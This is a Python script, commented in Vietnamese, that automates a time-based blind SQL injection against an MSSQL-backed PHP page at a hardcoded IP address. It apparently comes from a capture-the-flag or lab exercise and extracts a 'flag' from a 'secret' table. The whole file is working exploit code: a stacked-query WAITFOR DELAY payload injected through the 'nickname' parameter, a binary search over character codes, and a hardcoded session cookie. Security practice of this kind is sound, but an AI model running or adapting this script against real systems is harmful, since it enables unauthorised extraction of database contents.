import requests

# Khá rủi ro vì cookie có thể bị hết hạn hoặc bị server đổi khi trong lúc dò pass

# ========== CẤU HÌNH ==========
URL = "http://113.171.248.61:8005/sqli1.php"  # URL thực tế
COOKIE = {
    "PHPSESSID": "aco46m49c7823crrd1pinkuiih"  # Cookie có vai trò như 1 cái căn cước -> nói cách khác thì có nếu đăng nhập vào rồi thì sẽ được cấp 1 cookie, và việc gán cookie vào đây cũng tương đưỡng đã đăng nhập(học đươc từ csrf)
}
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "Referer": URL,
    "Accept-Encoding": "gzip, deflate, br",
    "Accept-Language": "en-US,en;q=0.9",
    "Upgrade-Insecure-Requests": "1",
    "Connection": "keep-alive"
}
MAX_LENGTH = 16      # Độ dài flag cần dò
DELAY = 4            # Thời gian delay trong payload
THRESHOLD = 4      # Thời gian phản hồi > THRESHOLD thì coi là đúng

# ========== TẠO PAYLOAD MSSQL (So sánh ASCII <= mid) ==========
def gen_payload(pos, ascii_mid):
    return f"'; IF (ASCII(SUBSTRING((SELECT TOP 1 flag FROM secret), {pos}, 1)) <= {ascii_mid}) WAITFOR DELAY '0:0:{DELAY}'--+-"

# ========== GỬI REQUEST KIỂM TRA SO SÁNH ASCII ==========
def is_ascii_leq(pos, ascii_mid):
    payload = gen_payload(pos, ascii_mid)
    params = { "nickname": payload }

    response = requests.get(URL, headers=HEADERS, cookies=COOKIE, params=params) #mỗi lần thế này là mỗi lần gửi request, và mỗi lần gửi thì lại có mỗi cookie khác nhau?
    delay = response.elapsed.total_seconds()

    print(f"[DEBUG] Vị trí {pos} - So sánh ASCII <= {ascii_mid} ({chr(ascii_mid)}) → {delay:.4f}s")
    return delay >= THRESHOLD

# ========== DÒ FLAG (Binary Search) ==========
def extract_flag():
    flag = ""
    print("[*] Bắt đầu khai thác Blind SQLi (MSSQL, Binary Search)...")

    for pos in range(1, MAX_LENGTH + 1):
        print(f"\n[*] Đang dò ký tự thứ {pos}...")

        low = 32     # Ký tự printable thấp nhất
        high = 126   # Ký tự printable cao nhất
        while low <= high:
            mid = (low + high) // 2
            print(f"[BINARY] pos={pos} → low={low}, mid={mid}, high={high}")

            if is_ascii_leq(pos, mid):
                high = mid - 1
            else:
                low = mid + 1

        found_char = chr(low)
        flag += found_char
        print(f"[+] Ký tự thứ {pos}: {found_char} → {flag}")

    print(f"\n[✔] Hoàn tất: flag = {flag}")

# ========== CHẠY ==========
extract_flag()
